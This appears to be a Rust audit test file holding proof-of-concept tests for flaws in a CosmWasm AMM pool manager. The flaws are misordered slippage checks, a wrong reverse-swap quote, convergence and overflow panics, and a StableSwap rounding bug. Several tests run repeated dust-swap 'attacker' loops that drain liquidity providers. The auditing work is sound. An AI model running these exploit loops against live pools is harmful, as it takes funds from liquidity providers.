// Hunt reviewer C: pool-manager proofs. Re-uses reviewer A's harness `H` (read-only).
#![allow(clippy::unwrap_used, dead_code)]

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::{
    PoolType, QueryMsg, ReverseSimulationResponse, SimulateSwapOperationsResponse, SwapOperation,
};
use cosmwasm_std::{coin, Decimal, Uint128, Uint256};

use super::hunt_a::{big_balances, zero_fees, H};
use crate::helpers::compute_swap;


fn fee_swap_pct(pct: u64) -> PoolFee {
    PoolFee {
        protocol_fee: Fee { share: Decimal::zero() },
        swap_fee: Fee { share: Decimal::percent(pct) },
        burn_fee: Fee { share: Decimal::zero() },
        extra_fees: vec![],
    }
}

/// C-01: assert_slippage_tolerance (helpers.rs:442-456) compares deposits[0]/deposits[1] with
/// pools[0]/pools[1]. `deposits` comes from aggregate_coins (sorted by denom, liquidity/commands.rs:57)
/// while `pools` is in pool-creation order. For a pool created as [uwhale, uluna] the two ratios are
/// for swapped assets: a perfectly balanced deposit is rejected and the inverse-ratio one is accepted.
#[test]
fn hunt_c01_cp_slippage_check_compares_mismatched_asset_order() {
    let mut h = H::new(big_balances());
    // creation order is NOT alphabetical. price: 1 uwhale = 4 uluna
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "ord");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(4_000_000_000, "uluna")], None, None, None).unwrap();

    // 1) a perfectly balanced deposit with a 1% slippage tolerance is REJECTED
    let r = h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(4_000_000, "uluna")], Some(Decimal::percent(1)), None, None);
    let e = format!("{:?}", r.unwrap_err());
    println!("balanced deposit: {e}");
    assert!(e.contains("MaxSlippageAssertion") || e.to_lowercase().contains("slippage"));
    // even with a 50% tolerance
    assert!(h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(4_000_000, "uluna")], Some(Decimal::percent(50)), None, None).is_err());

    // 2) the inverse-ratio deposit (16x off the pool price) PASSES the 1% check and the depositor is
    //    credited min(share) only: the excess is donated to the other LPs.
    let w0 = h.bal(2, "uwhale");
    let l0 = h.bal(2, "uluna");
    h.provide(2, &p, vec![coin(4_000_000, "uwhale"), coin(1_000_000, "uluna")], Some(Decimal::percent(1)), None, None).unwrap();
    h.withdraw_all(2, &p).unwrap();
    let whale_lost = w0 - h.bal(2, "uwhale");
    let luna_delta = h.bal(2, "uluna") as i128 - l0 as i128;
    println!("victim lost {whale_lost} uwhale of 4000000, uluna delta {luna_delta}");
    // deposit value in uwhale terms: 4.0M + 0.25M. more than 80% of it is gone despite slippage_tolerance = 1%
    let value_lost_in_whale = whale_lost as i128 - luna_delta / 4;
    assert!(value_lost_in_whale > 3_400_000, "{value_lost_in_whale}");

    // control: same liquidity, pool created in alphabetical order -> the check behaves as intended
    let q = h.create_pool(0, &["uluna", "uwhale"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "ord2");
    h.provide(1, &q, vec![coin(1_000_000_000, "uwhale"), coin(4_000_000_000, "uluna")], None, None, None).unwrap();
    h.provide(3, &q, vec![coin(1_000_000, "uwhale"), coin(4_000_000, "uluna")], Some(Decimal::percent(1)), None, None).unwrap();
    assert!(h.provide(3, &q, vec![coin(4_000_000, "uwhale"), coin(1_000_000, "uluna")], Some(Decimal::percent(1)), None, None).is_err());
}

/// C-02: reverse_simulate_swap_operations (queries.rs:264-287) does not reverse-simulate: for each hop it
/// runs a FORWARD simulation of `ask_amount` of token_out into token_in. The result is not the offer
/// needed to receive `ask_amount`; a user/integrator offering the quoted amount receives far less.
#[test]
fn hunt_c02_reverse_simulate_swap_operations_is_a_forward_swap_of_the_ask() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uluna", "uwhale"], vec![6, 6], fee_swap_pct(10), PoolType::ConstantProduct, "rs");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(4_000_000_000, "uluna")], None, None, None).unwrap();
    let ask = 40_000_000u128; // want 40M uluna out, paying uwhale
    let ops = vec![SwapOperation::MantraSwap {
        token_in_denom: "uwhale".to_string(),
        token_out_denom: "uluna".to_string(),
        pool_identifier: p.clone(),
    }];
    let quoted: SimulateSwapOperationsResponse = h.app.wrap().query_wasm_smart(
        &h.pm,
        &QueryMsg::ReverseSimulateSwapOperations { ask_amount: Uint128::new(ask), operations: ops.clone() },
    ).unwrap();
    let correct: ReverseSimulationResponse = h.app.wrap().query_wasm_smart(
        &h.pm,
        &QueryMsg::ReverseSimulation { ask_asset: coin(ask, "uluna"), offer_asset_denom: "uwhale".to_string(), pool_identifier: p.clone() },
    ).unwrap();
    println!("router reverse quote: {} uwhale; single-pool reverse quote: {} uwhale", quoted.amount, correct.offer_amount);
    // the router quote is ~20% below what is really needed
    assert!(quoted.amount.u128() * 100 < correct.offer_amount.u128() * 82);
    // offering the quoted amount really returns far less than the ask
    let l0 = h.bal(2, "uluna");
    h.swap(2, &p, coin(quoted.amount.u128(), "uwhale"), "uluna").unwrap();
    let got = h.bal(2, "uluna") - l0;
    println!("asked {ask} uluna, got {got}");
    assert!(got * 100 < ask * 82);
}

/// C-S03: calculate_stableswap_d (helpers.rs:30-93) runs only 32 Newton iterations and requires
/// |d - d_prev| <= 10^-ask_precision (1 atomic of an 18-decimals Decimal256). For 18-decimals pools that are
/// strongly imbalanced, or very small, the loop never meets the tolerance and every swap in that
/// direction reverts with ConvergeError, while LP minting (compute_d, 256 iterations) still works.
#[test]
fn hunt_c07_stableswap_d_does_not_converge_for_imbalanced_18_decimals_pools() {
    let e18 = 10u128.pow(18);
    // 1,000,000,000 : 1,000 tokens, amp 85
    let r = compute_swap(Uint256::from(2u8), Uint128::new(1_000_000_000 * e18), Uint128::new(1_000 * e18),
        Uint128::new(e18), zero_fees(), &PoolType::StableSwap { amp: 85 }, 18, 18);
    assert_eq!(r.unwrap_err(), crate::ContractError::ConvergeError);
    // tiny pool, only 1:3 imbalanced, amp 1
    let r = compute_swap(Uint256::from(2u8), Uint128::new(1_000_000_000_000_001), Uint128::new(3_000_000_000_000_001),
        Uint128::new(10_000_000_000_001), zero_fees(), &PoolType::StableSwap { amp: 1 }, 18, 18);
    assert_eq!(r.unwrap_err(), crate::ContractError::ConvergeError);
    // the same shapes with 6 decimals converge
    assert!(compute_swap(Uint256::from(2u8), Uint128::new(1_000_000_000 * 1_000_000), Uint128::new(1_000 * 1_000_000),
        Uint128::new(1_000_000), zero_fees(), &PoolType::StableSwap { amp: 85 }, 6, 6).is_ok());
}

/// C-S04: Decimal256Helper::to_uint256_with_precision (math.rs:40-44) computes 10^(18 - precision);
/// create_pool accepts any u8 as asset decimals. A StableSwap pool with an asset of more than 18 decimals
/// takes deposits but every swap panics (subtract with overflow).
#[test]
fn hunt_c08_stableswap_pool_with_more_than_18_decimals_cannot_swap() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uluna", "uwhale"], vec![6, 24], zero_fees(), PoolType::StableSwap { amp: 100 }, "d24");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    let reverted = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        h.swap(2, &p, coin(1_000_000, "uluna"), "uwhale").is_err()
    }))
    .unwrap_or(true);
    assert!(reverted);
}

/// C-S05: assert_max_spread (swap/perform_swap.rs:167) divides spread by (return + spread); a swap small
/// enough to return 0 with 0 spread panics with a division by zero instead of a clean error.
#[test]
fn hunt_c09_dust_swap_panics_in_max_spread_check() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uluna", "uwhale"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "dust");
    h.provide(1, &p, vec![coin(4_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    let res = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        h.swap(2, &p, coin(1, "uwhale"), "uluna").map(|_| ()).map_err(|e| format!("{e:?}"))
    }));
    println!("{res:?}");
    assert!(res.is_err(), "expected a panic (division by zero)");
}

/// C-06: StableSwap compute_swap (helpers.rs:196-222) returns ask_pool - y with y taken from a Newton loop
/// that stops within +-1 (helpers.rs:137-151) and no rounding in favour of the pool (Curve subtracts 1).
/// In any pool that is not perfectly balanced a 1-unit offer returns 2 units, in BOTH directions, and
/// fees round to 0 on such amounts, so every dust swap takes 1 unit from the LPs.
#[test]
fn hunt_c06_stableswap_dust_swaps_return_more_than_offered() {
    let mut h = H::new(big_balances());
    let fees = PoolFee {
        protocol_fee: Fee { share: Decimal::permille(1) },
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: Fee { share: Decimal::zero() },
        extra_fees: vec![],
    };
    let p = h.create_pool(0, &["uluna", "uwhale"], vec![6, 6], fees, PoolType::StableSwap { amp: 100 }, "dust");
    h.provide(1, &p, vec![coin(1_000_000_123_457, "uwhale"), coin(999_999_876_543, "uluna")], None, None, None).unwrap();
    let pool_before: amm::pool_manager::PoolsResponse = h.app.wrap().query_wasm_smart(
        &h.pm, &QueryMsg::Pools { pool_identifier: Some(p.clone()), start_after: None, limit: None }).unwrap();
    let sum_before: u128 = pool_before.pools[0].pool_info.assets.iter().map(|c| c.amount.u128()).sum();

    let w0 = h.bal(2, "uwhale");
    let l0 = h.bal(2, "uluna");
    let n = 1_000u128;
    for _ in 0..n {
        h.swap(2, &p, coin(1, "uwhale"), "uluna").unwrap();
        h.swap(2, &p, coin(1, "uluna"), "uwhale").unwrap();
    }
    let w1 = h.bal(2, "uwhale");
    let l1 = h.bal(2, "uluna");
    let pool_after: amm::pool_manager::PoolsResponse = h.app.wrap().query_wasm_smart(
        &h.pm, &QueryMsg::Pools { pool_identifier: Some(p.clone()), start_after: None, limit: None }).unwrap();
    let sum_after: u128 = pool_after.pools[0].pool_info.assets.iter().map(|c| c.amount.u128()).sum();
    println!("attacker: uwhale {w0} -> {w1}, uluna {l0} -> {l1}; pool total {sum_before} -> {sum_after}");
    // 2n swaps of 1 unit each: the attacker paid n of each asset and received 2n of each
    assert_eq!(w1 - w0, n);
    assert_eq!(l1 - l0, n);
    // the LPs lost exactly what the attacker gained
    assert_eq!(sum_before - sum_after, 2 * n);
}

/// C-06 scaled: when the ask asset has few decimals the free unit is worth much more than the offer.
/// Pool: uluna (6 decimals) / uwhale (2 decimals, e.g. a 2-decimals stablecoin), ~1M tokens each side.
/// Each swap offers 0.000001 uluna-token and receives 0.01 uwhale-token.
#[test]
fn hunt_c06_stableswap_dust_swaps_scaled_with_low_decimals_ask() {
    let mut h = H::new(big_balances());
    let fees = PoolFee {
        protocol_fee: Fee { share: Decimal::permille(1) },
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: Fee { share: Decimal::zero() },
        extra_fees: vec![],
    };
    let p = h.create_pool(0, &["uluna", "uwhale"], vec![6, 2], fees, PoolType::StableSwap { amp: 100 }, "dust2");
    // 1,000,100.000000 uluna-tokens and 999,900.00 uwhale-tokens
    h.provide(1, &p, vec![coin(1_000_100_000_000, "uluna"), coin(99_990_000, "uwhale")], None, None, None).unwrap();
    let w0 = h.bal(2, "uwhale");
    let l0 = h.bal(2, "uluna");
    let n = 500u128;
    let mut ok = 0u128;
    for _ in 0..n {
        // a swap that would return 0 panics in assert_max_spread (see hunt_c09) and costs nothing
        let r = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            h.swap(2, &p, coin(1, "uluna"), "uwhale").is_ok()
        }));
        if matches!(r, Ok(true)) {
            ok += 1;
        }
    }
    println!("{ok} of {n} dust swaps succeeded");
    let paid = l0 - h.bal(2, "uluna");
    let got = h.bal(2, "uwhale") - w0;
    println!("paid {paid} uluna (6 dec) = {} tokens; got {got} uwhale (2 dec) = {} tokens", paid as f64 / 1e6, got as f64 / 1e2);
    assert!(paid > 0 && paid == ok);
    // value received (in 6-decimals units) is at least 5000x the value paid
    assert!(got * 10_000 >= paid * 5_000);
}
